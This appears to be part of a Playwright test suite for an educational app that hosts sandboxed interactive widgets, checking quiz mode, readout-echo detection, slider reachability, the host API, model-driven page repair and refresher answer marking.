  expect('quiz: the .say line is hidden, its space kept', st.say === 'hidden' && st.sayH > 10 && /2\.01/.test(st.sayText), st);
  // The skeptic's case: with T at 2.00 s (the natural target) every fixed reference that reads 2
  // stays: the 2.00 s line's label, the mark's label, the bar, the SVG label and its ticks.
  const real = await app.page.evaluate(async () => { const s = await __q.m.set('L', 0.994); await new Promise((r) => setTimeout(r, 400)); return { T: s.outputs.T, change: __q.changes.length }; });
  st = await look();
  expect('quiz: get/set and change messages still carry the real outputs', near(real.T, 2, 0.001) && st.T === '?', { real, st });
  expect('quiz: nothing but the readout and .say is hidden, even references that read as the value (2.00 s line, bar, ticks, an SVG label, the plot\'s text alternative)',
    st.labels.includes('2.00 s') && st.labels.includes('Seconds pendulum') && st.bars[0] === '2.00 s' && st.barRole[0] === null &&
    JSON.stringify(st.svg) === JSON.stringify(['1:visible', '2:visible', '3:visible', 'seconds pendulum: 2 s:visible']) && /Seconds pendulum at 0\.994, 2/.test(st.alt), st);
  // A self-test on the mounted frame runs with the quiz off and puts it back.
  const rep = await app.page.evaluate(() => __q.m.selftest());
  st = await look();
  expect('quiz: the self-test never runs in quiz mode (it passes), and the quiz is back after it', rep.ok && st.T === '?' && st.say === 'hidden', { ok: rep.ok, errors: rep.errors, sweep: rep.sweep, st });
  await app.page.evaluate(() => __q.m.reveal());
  await app.page.waitForTimeout(300);
  st = await look();
  expect('reveal(): everything shows again', st.T === '2.00 s' && st.role === null && st.say === 'visible', st);
  // Moved in the page, the frame loads the kit again: after a reveal it stays revealed; with a quiz on, it is hidden again.
  await app.page.evaluate(async () => { __q.b.appendChild(__q.m.el); await new Promise((r) => setTimeout(r, 1500)); });
  st = await look();
  expect('a frame moved after reveal() loads again with nothing hidden', st.T === '2.01 s' && st.say === 'visible', st);
  await app.page.evaluate(async () => { __q.m.quiz('T'); await new Promise((r) => setTimeout(r, 300)); __q.a.appendChild(__q.m.el); await new Promise((r) => setTimeout(r, 1500)); });
  st = await look();
  expect('quiz(id) hides it again, and a reload keeps it hidden (the host sends the quiz after every ready)', st.T === '?' && st.say === 'hidden' && st.bars[0] === '2.00 s', st);
  await app.page.evaluate(async () => { __q.m.quiz(null); await new Promise((r) => setTimeout(r, 300)); });
  st = await look();
  expect('quiz(null) ends it too', st.T === '2.01 s' && st.say === 'visible', st);
  const qerr = await app.page.evaluate(() => { const e = __q.errors.slice(); __q.m.destroy(); return e; });
  expect('no frame errors in quiz mode', !qerr.length, qerr);

  // So the self-test fails a page that prints a readout's value anywhere else (echoes): a label, an
  // aria-label or a plot label that follows it. A fixed reference or an axis tick that matches it at
  // one setting, and Dan's own input while the output equals it, are not echoes.
  const qtest = (html) => app.page.evaluate((h) => U.sandbox.test(h, { widths: [340] }), html);
  const echo = (svg, js) => body(plain + '\n' + js, { html: '<div id="p"></div><svg viewBox="0 0 340 60" width="100%" role="img" aria-label="x">' + svg + '</svg>' });
  const said = (r, re) => (r.sweep.problems || []).some((m) => re.test(m));
  let er = await qtest(echo('<text id="t" x="20" y="30" font-size="14"></text>', "K.update((p, o) => { K.$('#t').textContent = 'covered ' + K.fmt(o.y) + ' m'; });"));
  expect('echo: an SVG label that prints the readout\'s value fails, naming it and the fix',
    !er.ok && said(er, /^output "y" has a readout, and the text "covered [^"]+" \(<text#t[.\w-]*>\) prints its value too: while Dan answers a check on it, the app hides only the readout and the \.say line, so this gives the answer away\. Show that value in its readout alone/), er.sweep);
  er = await qtest(echo('', "K.update((p, o) => K.$('svg').setAttribute('aria-label', 'Y is now ' + K.fmt(o.y)));"));
  expect('echo: ...so does an aria-label that follows it', !er.ok && said(er, /output "y" has a readout, and the aria-label of <svg[.\w-]*> \("Y is now [^"]+"\) prints its value too/), er.sweep);
  er = await qtest(echo('', "const pl = K.plot('#p', { x: { min: 0, max: 1 }, y: { min: 0, max: 2 } });\nK.update((p, o) => pl.draw({ series: [{ fn: (x) => 2 * x }], marks: [{ x: p.a, y: o.y, label: 'Y ' + K.fmt(o.y) }] }));"));
  expect('echo: ...and a plot label that follows it', !er.ok && said(er, /output "y" has a readout, and the plot label "Y [^"]+" prints its value too/), er.sweep);
  er = await qtest(echo('<text x="20" y="30" font-size="14">limit 2</text><text x="120" y="30" font-size="14">0</text><text x="160" y="30" font-size="14">1</text><text x="200" y="30" font-size="14">2</text><text x="240" y="30" font-size="14">1.6x</text>', ''));
  expect('echo: fixed labels and ticks that match the value at one setting each pass', er.ok, er.sweep);
  er = await qtest(body("K.model((p) => ({ y: Math.min(p.a, 0.6) }));\nK.update((p) => { K.$('#t').textContent = 'your push ' + K.fmt(p.a); });", { html: '<svg viewBox="0 0 340 60" width="100%" role="img" aria-label="x"><text id="t" x="20" y="30" font-size="14"></text></svg>' }));
  expect('echo: Dan\'s own input, equal to the output up to a limit, is not an echo', er.ok, er.sweep);
  er = await qtest(echo('<text x="20" y="30" font-size="14">id 0x3fa1b2c</text>', "K.update((p, o) => { K.$('svg text').textContent = 'id 0x3fa' + K.fmt(o.y) + 'b2c'; });"));
  expect('echo: digits inside a code or word are not the value', er.ok, er.sweep);

  // reach().exact: does some step of the control show the target exactly?
  const dp0 = body("K.model((p) => ({ y: p.a * 2 }));").replace("K.readout({ id: 'y', label: 'Y', into: '#o' });", "K.readout({ id: 'y', label: 'Y', decimals: 0, into: '#o' });");
  const ex = await app.page.evaluate(async ([b, b0]) => ({
    shown: await U.sandbox.reach(b, { control: 'a', output: 'y', target: 1.4, tolerance: 0.05, decimals: 1 }),
    between: await U.sandbox.reach(b, { control: 'a', output: 'y', target: 1.5, tolerance: 0.1, decimals: 1 }),
    coarse: await U.sandbox.reach(b, { control: 'a', output: 'y', target: 1.5, tolerance: 0.1, decimals: 0 }),
    asShown: await U.sandbox.reach(b, { control: 'a', output: 'y', target: 1.5, tolerance: 0.1 }),
    readout: await U.sandbox.reach(b0, { control: 'a', output: 'y', target: 1.5, tolerance: 0.1 }),
  }), [body(plain), dp0]);
  expect('reach().exact: a step shows the target exactly at the decimals given', ex.shown.reachable && ex.shown.exact === true, ex.shown);
  expect('reach().exact: reachable within tolerance, but no step shows it exactly', ex.between.reachable && ex.between.exact === false, ex.between);
  expect('reach().exact: at 0 decimals, 1.6 shows as the target 1.5 does ("2")', ex.coarse.exact === true, ex.coarse);
  expect('reach().exact: without decimals, as the page\'s readout rounds it', ex.asShown.exact === false && ex.readout.exact === true, { asShown: ex.asShown, readout: ex.readout });
  // Fine sliders (skeptic round 2): reach() looks at the target's own step and at every step between
  // two tried settings on either side of the target, so 0-5000 in ones and 0-100 in hundredths are
  // judged on their own steps; −0 counts as 0 for exact.
  const fine = (ctl, model) => '<div class="k-controls" id="c"></div><script>\n' + ctl + '\n' + model + "\nK.check('one', () => true);\nK.ready();\n</script>";
  const rf = await app.page.evaluate(async ([a, b, c, d]) => ({
    ones: await U.sandbox.reach(a, { control: 'n', output: 'y', target: 2468, tolerance: 0 }),
    own: await U.sandbox.reach(d, { control: 'n', output: 'y', target: 1234, tolerance: 0 }),
    hundredths: await U.sandbox.reach(b, { control: 'p', output: 'y', target: 99.99, tolerance: 0.005, decimals: 2 }),
    zero: await U.sandbox.reach(c, { control: 'a', output: 'y', target: 0, tolerance: 0, decimals: 2 }),
  }), [
    fine("K.control({ id: 'n', label: 'N', min: 0, max: 5000, step: 1, value: 10, into: '#c' });", 'K.model((p) => ({ y: 2 * p.n }));'),
    fine("K.control({ id: 'p', label: 'P', min: 0, max: 100, step: 0.01, value: 10, into: '#c' });", 'K.model((p) => ({ y: 3 * p.p }));'),
    fine("K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.1, value: 0.5, into: '#c' });", 'K.model((p) => ({ y: -p.a * 0.001 }));'),
    fine("K.control({ id: 'n', label: 'N', min: 0, max: 5000, step: 1, value: 10, into: '#c' });", 'K.model((p) => ({ y: p.n }));'),
  ]);
  expect('reach(): a slider of 5,000 steps reaches 2 × 1234 exactly (the step between two tried ones)', rf.ones.reachable && rf.ones.exact && rf.ones.best.value === 1234, rf.ones);
  expect('reach(): ...and the target\'s own step (output = the control)', rf.own.reachable && rf.own.exact && rf.own.best.value === 1234, rf.own);
  expect('reach(): a slider in hundredths reaches 3 × 33.33 = 99.99', rf.hundredths.reachable && rf.hundredths.exact && rf.hundredths.best.value === 33.33, rf.hundredths);
  expect('reach(): an output of −0 shows the target 0 exactly', rf.zero.reachable && rf.zero.exact === true, rf.zero);
  expect('no page errors in the quiz tests', !app.errors.length, app.errors);
  await app.close();
}

// ---------- the exemplars and the KIT.md example pass, with zero page errors ----------
section('exemplars and the host API');
{
  let sampleHandler = null;
  const app = await openApp({ width: 360, height: 800, file: PAGE, sample: (input, info) => sampleHandler(input, info) });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  const test = (html, o) => app.page.evaluate(([h, opts]) => U.sandbox.test(h, opts), [html, o || {}]);
  for (const ex of examples.concat([{ name: 'KIT.md example', body: kitExample }])) {
    const t0 = Date.now();
    const r = await test(ex.body, { widths: [340, 720, 1040] });
    expect(ex.name + ' passes at 340, 720 and 1040 (' + (Date.now() - t0) + ' ms)', r.ok && r.widths.every((w) => w.ok) && !r.overflow && r.sweep.ok && !r.errors.length, r);
    expect(ex.name + ': 3+ checks, all pass, one cites a source', r.checks.length >= 3 && r.checks.every((c) => c.ok) && r.checks.some((c) => /^https:\/\//.test(c.source || '')), r.checks);
    expect(ex.name + ': no warnings', !(r.warnings || []).length, r.warnings);
    // In the lesson's frames (a 360 / 390 px phone, a column, the laptop's two widths) at Text
    // sizes M and XL: it passes, and no word splits ("German/y").
    for (const size of [16, 20]) {
      const all = await app.page.evaluate(([h, sz]) => U.sandbox.test(h, { widths: [338, 368, 720, 926, 1086], theme: Object.assign(U.sandbox.theme(), { size: sz }) }), [ex.body, size]);
      expect(ex.name + ' at Text size ' + (size === 20 ? 'XL' : 'M') + ' in 338, 368, 720, 926 and 1086 px frames: passes, every word whole, nothing cut off',
        all.ok && !all.clipped.length && !(all.warnings || []).length, all.clipped.concat(all.errors, all.sweep.problems, all.warnings || []));
    }
  }

  // mount: ready, get/set, sandbox, spoofed messages, keyboard, onChange, theme, errors, destroy
  const brayton = examples.find((e) => e.kind === 'quantity').body;
  const m = await app.page.evaluate(async (html) => {
    window.__changes = []; window.__errs = [];
    const box = document.createElement('div');
    box.id = 'host';
    document.body.appendChild(box);
    window.__m = U.sandbox.mount(box, { html, title: 'Brayton', onChange: (s) => window.__changes.push(s), onError: (e) => window.__errs.push(e) });
    const checks = await window.__m.ready;
    const f = window.__m.frame;
    return { checks, sandbox: f.getAttribute('sandbox'), state: f.parentNode.dataset.state, h: f.getBoundingClientRect().height };
  }, brayton);
  expect('mount: ready resolves with the passing checks', m.checks.length === 5 && m.checks.every((c) => c.ok), m.checks);
  expect('mount: the frame is sandboxed with allow-scripts only', m.sandbox === 'allow-scripts', m.sandbox);
  await app.page.waitForTimeout(400);
  const sized = await app.page.evaluate(() => ({ h: __m.frame.getBoundingClientRect().height, state: __m.el.dataset.state }));
  expect('mount: the frame grows to its content and shows', sized.h > 600 && sized.state === 'live', sized);
  const s1 = await app.page.evaluate(() => __m.get());
  expect('get() returns params and outputs', s1.params.r === 8 && near(s1.outputs.eff, 44.7955, 1e-3), s1);
  const s2 = await app.page.evaluate(() => __m.set('r', 10));
  expect('set() moves a control and returns the new state', s2.params.r === 10 && near(s2.outputs.eff, 48.2053, 1e-3), s2);
  const bad = await app.page.evaluate(() => __m.set('nope', 1).then(() => 'resolved', (e) => e.code));
  expect('set() on an unknown id rejects', bad === 'kit_error', bad);
  const spoof = await app.page.evaluate(async () => {
    await new Promise((r) => setTimeout(r, 400));   // let the frame settle after set()
    const before = __m.frame.style.height;
    window.postMessage({ src: 'kit', type: 'height', px: 7 }, '*');
    await new Promise((r) => setTimeout(r, 150));
    return before === __m.frame.style.height;
  });
  expect('messages not from the frame itself are ignored', spoof);
  const frame = app.page.frames().find((f) => f !== app.page.mainFrame());
  await frame.focus('#k-r');
  await app.page.keyboard.press('ArrowRight');
  await app.page.waitForTimeout(450);
  const change = await app.page.evaluate(() => window.__changes[window.__changes.length - 1]);
  expect('the slider works from the keyboard and the host hears the change', change && change.params.r === 11 && near(change.outputs.eff, 100 * (1 - Math.pow(11, -0.4 / 1.4)), 1e-6), change);
  const shown = await frame.evaluate(() => ({ out: document.querySelector('output').textContent, eff: document.querySelector('[data-id="eff"] .k-readout-value').textContent, aria: document.querySelector('#k-r').getAttribute('aria-valuetext') }));
  expect('the live value, readout and aria-valuetext follow', shown.out === '11:1' && shown.eff === '49.6%' && shown.aria === '11:1', shown);
  await app.page.evaluate(() => { document.documentElement.dataset.muTheme = 'dark'; });
  await app.page.waitForTimeout(300);
  const dark = await frame.evaluate(() => ({ dark: K.theme.dark, attr: document.documentElement.dataset.theme, bg: getComputedStyle(document.body).backgroundColor }));
  const hostTheme = await app.page.evaluate(() => U.sandbox.theme());
  expect('the frame follows the app into dark mode', dark.dark && dark.attr === 'dark' && hostTheme.dark && hostTheme.c.bg.toLowerCase() === '#1a2029', { dark, hostTheme });
  await app.page.evaluate(() => { document.documentElement.dataset.muTheme = 'light'; });
  // Text size: the setting scales the app's root font size (--fs stays 1.125rem), and the kit size
  // follows: 16 / 18 / 20 px at M / L / XL. Inside the frame the body and rem sizes both follow.
  const sizes = await app.page.evaluate(() => ['s', 'm', 'l', 'xl'].map((s) => { document.documentElement.dataset.size = s; return U.sandbox.theme().size; }));
  expect('theme().size follows Text size: 16 / 16 / 18 / 20 at S / M / L / XL', sizes.join() === '16,16,18,20', sizes);
  await app.page.waitForTimeout(300);
  const xl = await frame.evaluate(() => ({ size: K.theme.size, root: getComputedStyle(document.documentElement).fontSize, body: getComputedStyle(document.body).fontSize,
    readout: getComputedStyle(document.querySelector('.k-readout-label')).fontSize }));
  expect('at XL the frame\'s text is 20 px, rem sizes too (readout label 17 px)', xl.size === 20 && xl.root === '20px' && xl.body === '20px' && xl.readout === '17px', xl);
  await app.page.evaluate(() => { delete document.documentElement.dataset.size; });
  await app.page.waitForTimeout(300);
  const m16 = await frame.evaluate(() => getComputedStyle(document.body).fontSize);
  expect('back at M the frame\'s text is 16 px again', m16 === '16px', m16);
  const st = await app.page.evaluate(() => __m.selftest());
  expect('selftest() on a mounted frame returns a passing report', st.ok && st.checks.length === 5, st);
  await app.page.evaluate(() => __m.destroy());
  const gone = await app.page.evaluate(() => __m.get().then(() => 'resolved', (e) => e.code + ':' + !!document.querySelector('#host .kit-frame')));
  expect('destroy() removes the frame and later requests reject', gone === 'gone:false', gone);

  // K.stage: the controls sit beside the visual in a laptop-wide frame, under it in a phone-wide
  // one, and beside: false keeps them under it at any width.
  await app.page.setViewportSize({ width: 1280, height: 900 });
  const staged = examples.find((e) => /K\.stage\('#plot', '#controls'/.test(e.body));
  expect('an exemplar shows K.stage with a plot', !!staged);
  const stacked = staged.body.replace(/K\.stage\('#plot', '#controls'(, \{ max: (\d+) \})?\)/, (_, __, max) => "K.stage('#plot', '#controls', { " + (max ? 'max: ' + max + ', ' : '') + 'beside: false })');
  expect('the stacked variant really sets beside: false', stacked.includes('beside: false'));
  for (const [html, w, want] of [[staged.body, 1048, 'beside'], [staged.body, 360, 'under'], [stacked, 1048, 'under']]) {
    await app.page.evaluate(async ([h, width]) => {
      const box = document.createElement('div');
      box.style.width = width + 'px';
      document.body.appendChild(box);
      window.__probe = U.sandbox.mount(box, { html: h });
      await window.__probe.ready;
    }, [html, w]);
    const fr = app.page.frames().filter((f) => f !== app.page.mainFrame()).pop();
    const got = await fr.evaluate(() => {
      const st = document.querySelector('.k-stage');
      const a = st.children[0].getBoundingClientRect(), b = st.children[1].getBoundingClientRect();
      return b.left >= a.right - 1 && b.top < a.bottom ? 'beside' : b.top >= a.bottom - 1 ? 'under' : 'overlap';
    });
    expect('K.stage at ' + w + ' px' + (html === stacked ? ' with beside: false' : '') + ': controls ' + want + ' the visual', got === want, got);
    await app.page.evaluate(() => { __probe.destroy(); });
  }
  // Halos: dark labels on the page get one; a white label on a navy box does not.
  await app.page.evaluate(async () => {
    const box = document.createElement('div');
    box.style.width = '600px';
    document.body.appendChild(box);
    window.__halo = U.sandbox.mount(box, { html: '<svg viewBox="0 0 340 80" width="100%" role="img" aria-label="x"><line x1="0" y1="20" x2="340" y2="20" stroke="black"/><text id="dark" x="10" y="24" fill="var(--k-ink)">on the page</text><rect x="150" y="40" width="150" height="30" fill="var(--k-accent2)"/><text id="light" x="160" y="60" fill="var(--k-on-accent2)">on navy</text><text id="nofill" x="10" y="70">no fill</text><g fill="var(--k-warn)"><text id="ingroup" x="10" y="78">group fill</text></g>' +
      '<text id="outline" x="10" y="50" font-size="16" fill="none" stroke="#17324D" stroke-width="1.5">outlined</text><text id="own" x="220" y="24" fill="var(--k-ink)" stroke="#C0392B" stroke-width="0.5">own stroke</text></svg>' +
      '<svg viewBox="0 0 100 60" width="100%" role="img" aria-label="y"><line x1="0" y1="30" x2="100" y2="30" stroke="var(--k-accent2)" stroke-width="0.8"/><text id="small" x="52" y="28" font-size="5">peak</text></svg>' +
      '<script>K.model(() => ({})); K.check("a", () => true); K.ready();</script>' });
    await window.__halo.ready;
  });
  await app.page.waitForTimeout(200);
  const hf = app.page.frames().filter((f) => f !== app.page.mainFrame()).pop();
  const halo = await hf.evaluate(() => ({ dark: document.getElementById('dark').classList.contains('k-halo'), light: document.getElementById('light').classList.contains('k-halo'), paint: getComputedStyle(document.getElementById('dark')).paintOrder,
    nofill: getComputedStyle(document.getElementById('nofill')).fill, ink: getComputedStyle(document.body).color, group: getComputedStyle(document.getElementById('ingroup')).fill, warn: K.theme.c.warn }));
  expect('a dark label crossing a line gets a page-coloured halo; white text on navy does not', halo.dark && !halo.light && /stroke/.test(halo.paint), halo);
  expect('text with no fill of its own takes the theme ink (not black), and a group fill still wins', halo.nofill === halo.ink && halo.group !== halo.ink, halo);
  const own = await hf.evaluate(() => {
    const look = (id) => { const t = document.getElementById(id), cs = getComputedStyle(t); return { halo: t.classList.contains('k-halo'), stroke: cs.stroke, width: parseFloat(cs.strokeWidth), size: parseFloat(cs.fontSize) }; };
    return { outline: look('outline'), own: look('own'), small: look('small') };
  });
  expect('outlined text and text with its own stroke keep that stroke: no halo over it (audit 3, #44)',
    !own.outline.halo && own.outline.stroke === 'rgb(23, 50, 77)' && !own.own.halo && own.own.stroke === 'rgb(192, 57, 43)', own);
  expect('the halo is sized to the text, so a 5-unit label in a 100-unit drawing gets a thin one', own.small.halo && Math.abs(own.small.width / own.small.size - 0.25) < 0.02, own.small);
  await app.page.evaluate(() => { __halo.destroy(); });
  await app.page.setViewportSize({ width: 360, height: 800 });

  expect('no page errors on the host page so far', app.errors.length === 0, app.errors);
  const late = body(plain + "\nsetTimeout(() => { throw new Error('late trouble'); }, 50);");
  const lateLine = late.split('\n').findIndex((l) => l.includes('late trouble')) + 1;
  const errs = await app.page.evaluate(async (html) => {
    const got = [];
    const mm = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => got.push(e) });
    await mm.ready;
    await new Promise((r) => setTimeout(r, 300));
    mm.destroy();
    return got;
  }, late);
  expect('a runtime error reaches onError with its body line', errs.some((e) => e.includes('late trouble') && e.includes('(body line ' + lateLine + ')')), errs);
  app.errors.splice(0); // that error was thrown on purpose inside the frame

  // extract()
  const ex = await app.page.evaluate(() => [
    U.interactive.extract('Here you go:\n```html\n<p>a</p>\n<script>K.ready()</script>\n```\nEnjoy!'),
    U.interactive.extract('<!DOCTYPE html><html><head><title>t</title><meta charset="utf-8"><style>p{}</style></head><body class="x"><p>b</p></body></html>'),
    U.interactive.extract('Sure! <div>c</div> trailing words'),
    U.interactive.extract('no html at all'),
  ]);
  expect('extract() takes the fenced block', ex[0] === '<p>a</p>\n<script>K.ready()</script>', ex[0]);
  expect('extract() strips doctype/html/head/body but keeps head styles', ex[1] === '<style>p{}</style><p>b</p>', ex[1]);
  expect('extract() drops prose around bare HTML', ex[2] === '<div>c</div>', ex[2]);
  expect('extract() returns empty text when there is no HTML', ex[3] === '', ex[3]);

  // build(): a broken first reply is repaired; prompts are routed by TASK on the complex tier
  const good = examples.find((e) => e.kind === 'quantity').body;
  const broken = good.replace('K.ready();', '').replace("K.near(K.at({ r: 10 }).eff, 48.205, 0.001)", "K.near(K.at({ r: 10 }).eff, 50, 0.001)");
  let seen = [];
  sampleHandler = (input, info) => {
    seen.push({ task: taskOf(input), tier: info.tier, text: typeof input === 'string' ? input : JSON.stringify(input) });
    return seen.length === 1 ? 'Here is the interactive.\n```html\n' + broken + '\n```' : good;
  };
  const res = await app.page.evaluate(async ([t, i, l]) => {
    const status = [];
    const r = await U.interactive.build(t, i, l, { onStatus: (s) => status.push(s) });
    return { r, status };
  }, [topic, topic.ideas[0], lesson]);
  expect('build(): repairs a failing body and returns it', res.r && res.r.attempts === 2 && res.r.selftest.ok && res.r.html.includes('K.ready()') && res.r.title === 'Pressure ratio and efficiency', res.r && { attempts: res.r.attempts, ok: res.r.selftest.ok });
  expect('build(): asks build-interactive then repair-interactive on the complex tier', seen.map((s) => s.task + '/' + s.tier).join() === 'build-interactive/complex,repair-interactive/complex', seen.map((s) => s.task + '/' + s.tier));
  expect('build(): the repair prompt carries the failures and the failing body',
    /K\.ready\(\) was never called/.test(seen[1].text) && /Check failed: "r = 10 gives 48\.2%/.test(seen[1].text) && seen[1].text.includes('eff, 50, 0.001'), seen[1].text.slice(0, 1500));
  expect('build(): reports its progress', res.status.length >= 3, res.status);

  seen = [];
  sampleHandler = (input, info) => { seen.push({ task: taskOf(input), tier: info.tier }); return broken; };
  const none = await app.page.evaluate(([t, i, l]) => U.interactive.build(t, i, l), [topic, topic.ideas[0], lesson]);
  expect('build(): gives up with null after the first try and two repairs', none === null && seen.length === 3, seen);

  seen = [];
  const noIds = good.replace(/id: 'eff'/g, "id: 'efficiency'").replace(/\.eff\b/g, '.efficiency').replace(/eff: pct/g, 'efficiency: pct');
  sampleHandler = (input) => { seen.push(typeof input === 'string' ? input : ''); return seen.length === 1 ? noIds : good; };
  const fixedIds = await app.page.evaluate(([t, i, l]) => U.interactive.build(t, i, l), [topic, topic.ideas[0], lesson]);
  expect('build(): a page missing an id a lesson check needs is sent back', fixedIds && fixedIds.attempts === 2 && /Missing output "eff"/.test(seen[1] || ''), fixedIds && fixedIds.attempts);

  seen = [];
  sampleHandler = () => { seen.push(1); return good; };
  const skip = await app.page.evaluate(([t, i, l]) => U.interactive.build(t, i, Object.assign({}, l, { interactive: null })), [topic, topic.ideas[0], lesson]);
  expect('build(): no brief, no call, null', skip === null && seen.length === 0);

  expect('no page errors on the host page', app.errors.length === 0, app.errors);
  await app.close();
}

// ---------- screenshots: every exemplar at 360 and 1280, light and dark ----------
section('refresher pieces: typed answers, written answers, the case file, the summary');
{
  const FX = join(ROOT, 'tests', 'fixtures');
  const rbody = readFileSync(join(FX, 'refresher-body.html'), 'utf8');
  const kase = JSON.parse(readFileSync(join(FX, 'refresher-case.json'), 'utf8'));
  const parts = JSON.parse(readFileSync(join(FX, 'refresher-parts.json'), 'utf8'));
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  const rep = await app.page.evaluate(([h, k, l]) => U.sandbox.test(h, { kase: k, lesson: l }), [rbody, kase, parts]);
  expect('with its case file and lesson parts the refresher page passes, its typed answer graded and its written question shown',
    rep.ok && rep.answers.length === 1 && rep.answers[0].id === '1b' && rep.answers[0].ok && rep.written.join() === 'b1', { ok: rep.ok, sweep: rep.sweep, errors: rep.errors, clipped: rep.clipped, answers: rep.answers, written: rep.written });
  const bare = await app.page.evaluate((h) => U.sandbox.test(h, { widths: [340] }), rbody);
  const bp = bare.sweep.problems.join(' | ');
  expect('without them it fails, naming the written question, the figure and the summary it could not find',
    !bare.ok && /K\.written "b1": the lesson has no written question "b1"/.test(bp) && /K\.figure\("1a"\)/.test(bp) && /K\.summary: the lesson has no summary/.test(bp), bp);
  const slipBody = rbody.replace("slips: [{ value: 23.08,", "slips: [{ value: 13.331,").replace("accept: [13.32]", "accept: [13.32], tolerance: 0.5");
  const sr = await app.page.evaluate(([h, k, l]) => U.sandbox.test(h, { widths: [340], kase: k, lesson: l }), [slipBody, kase, parts]);
  const sp = sr.sweep.problems.join(' | ');
  expect('a slip the answer\'s own tolerance accepts, and a tolerance wide enough to pass a near miss, fail the sweep',
    !sr.ok && /the slip 13\.33 is accepted as right/.test(sp) && /a near miss, .* is accepted: the tolerance is too wide/.test(sp) && sr.answers[0].ok === false, sp);

  // Live: typed answers in the frame, carried forward, the written answer with and without Claude.
  const marks = [];
  await app.page.exposeFunction('__mark', (w) => { marks.push(w); });
  async function mountR(withClaude) {
    await app.page.evaluate(async ([h, k, l, c]) => {
      if (window.rm) window.rm.destroy();
      const box = document.body.appendChild(document.createElement('div'));
      box.style.cssText = 'max-width:720px;margin:16px auto;padding:0 16px';
      window.rm = U.sandbox.mount(box, { html: h, kase: k, lesson: l, onWritten: c ? (w) => { window.__mark(w); return new Promise((r) => setTimeout(() => r({ met: w.go === 2 ? [true, true, true, false] : [true, false, true, false], nailed: 'You have the cause.', followUp: 'What is chosen from Ib?', wrong: w.go === 1 ? 'The cable does not set the voltage at the board.' : '' }), 200)); } : undefined });
      await window.rm.ready;
    }, [rbody, kase, parts, withClaude]);
    return app.page.frameLocator('iframe.kit-iframe').last();
  }
  let fr = await mountR(true);
  const inp = fr.locator('.k-answer-input');
  expect('the typed answer is a decimal keypad field with its unit', (await inp.getAttribute('inputmode')) === 'decimal' && (await fr.locator('.k-answer-unit').textContent()) === 'A');
  await inp.fill('23.08');
  await fr.getByRole('button', { name: 'Check', exact: true }).click();
  const st1 = await fr.locator('.k-answer').getAttribute('data-state');
  const fb1 = await fr.locator('#fbA').textContent();
  await inp.fill('13.32');
  await inp.press('Enter');
  const st2 = await fr.locator('.k-answer').getAttribute('data-state');
  expect('a named slip is wrong with its hint; the figure from unrounded working is right; Enter checks', st1 === 'wrong' && /line current/.test(fb1) && st2 === 'right', { st1, fb1, st2 });
  expect('the earlier part is carried forward at the case file\'s figure, ticked', /\(a\)\s*Design current, Ib\s*23\.08 A/.test(await fr.locator('.k-cr').textContent()) && await fr.locator('.k-cr .k-mk.tick').count() === 1);
  // Written: marked by "Claude" (the host), ticks and rings, the wrong statement in red, one more go, then the model answer.
  await app.page.evaluate(() => window.rm.set('step', 1));
  await fr.locator('.k-written-input').fill('x');
  await fr.getByRole('button', { name: 'Check my answer' }).click();
  expect('too few words are not sent', marks.length === 0 && /Write a sentence/.test(await fr.locator('.k-written .k-answer-msg').textContent()));
  await fr.locator('.k-written-input').fill('The submain drops volts, so the board is below 400 V.');
  await fr.getByRole('button', { name: 'Check my answer' }).click();
  await fr.locator('.k-mark .k-pts').waitFor({ timeout: 5000 });
  const m1 = await fr.locator('.k-mark').evaluate((el) => ({ made: el.querySelectorAll('li.made .k-mk.tick').length, miss: el.querySelectorAll('li.miss .k-mk.ring').length, wrong: (el.querySelector('.k-wrong') || {}).textContent || '',
    aim: el.querySelector('.k-aim').textContent, cite: el.querySelectorAll('li small').length, model: !el.closest('.k-written').querySelector('.k-model').hidden, send: el.closest('.k-written').querySelector('.k-written-send').hidden }));
  expect('marked: two ink ticks, two dashed rings, no citations shown (Dan, 20 Oct), "any three", the wrong statement named, no model answer yet',
    marks.length === 1 && marks[0].go === 1 && m1.made === 2 && m1.miss === 2 && /isn't right: The cable/.test(m1.wrong) && /any three/.test(m1.aim) && m1.cite === 0 && !m1.model && m1.send, { marks, m1 });
  await fr.getByRole('button', { name: 'Another go' }).click();
  await fr.locator('.k-written-input').fill('The submain drops volts, so the board is lower, more current flows, and the device and cable are chosen from Ib.');
  await fr.getByRole('button', { name: 'Check my answer' }).click();
  await app.page.waitForFunction(() => true);
  await fr.locator('.k-model:not([hidden])').waitFor({ timeout: 5000 });
  expect('the second go is marked as go 2 with his earlier words gone, then the model answer shows; no third go',
    marks.length === 2 && marks[1].go === 2 && await fr.locator('.k-mark li.made').count() === 3 && await fr.getByRole('button', { name: 'Another go' }).count() === 0 && await fr.locator('.k-wrong').count() === 0);
  await app.page.screenshot({ path: join(SHOTS, 'refresher-written-360-light.png'), fullPage: true });
  // Without Claude: the points as a checklist he ticks himself; each tick goes to the host.
  fr = await mountR(false);
  await app.page.evaluate(() => window.rm.set('step', 1));
  await fr.locator('.k-written-input').fill('The submain drops volts, so the board is below 400 V.');
  await fr.getByRole('button', { name: 'Check my answer' }).click();
  await fr.locator('.k-mark[data-self]').waitFor({ timeout: 5000 });
  const boxes = fr.getByRole('checkbox', { name: 'I made this point' });
  const n0 = await boxes.count();
  await boxes.nth(0).click();
  const ticked = await fr.locator('.k-pt-tick[aria-checked="true"]').count();
  await fr.getByRole('button', { name: 'Model answer' }).click();
  expect('no Claude: the four points to tick, a tick sticks, the model answer on request, no red',
    n0 === 4 && ticked === 1 && /could not be reached/.test(await fr.locator('.k-aim').textContent()) && await fr.locator('.k-model:not([hidden])').count() === 1 && await fr.locator('.k-wrong').count() === 0);
  // The summary card, with the case file's figures.
  await app.page.evaluate(() => window.rm.set('step', 2));
  const card = await fr.locator('.k-summary').textContent();
  expect('the summary card: title, rule, traps with no citation shown (Dan, 20 Oct), the case figures, where it lives',
    /Design current, Ib/.test(card) && /Three-phase: Ib = P/.test(card) && /Output alone:/.test(card) && !/Slides p\.17/.test(card) && /Delta, per cable\s*13\.33 A/.test(card) && /Where it lives: your slides/.test(card), card);
  // Shown answer: carried forward at the course's figure, and said so.
  await app.page.evaluate(() => window.rm.set('step', 0));
  await fr.getByRole('button', { name: 'Show me' }).click();
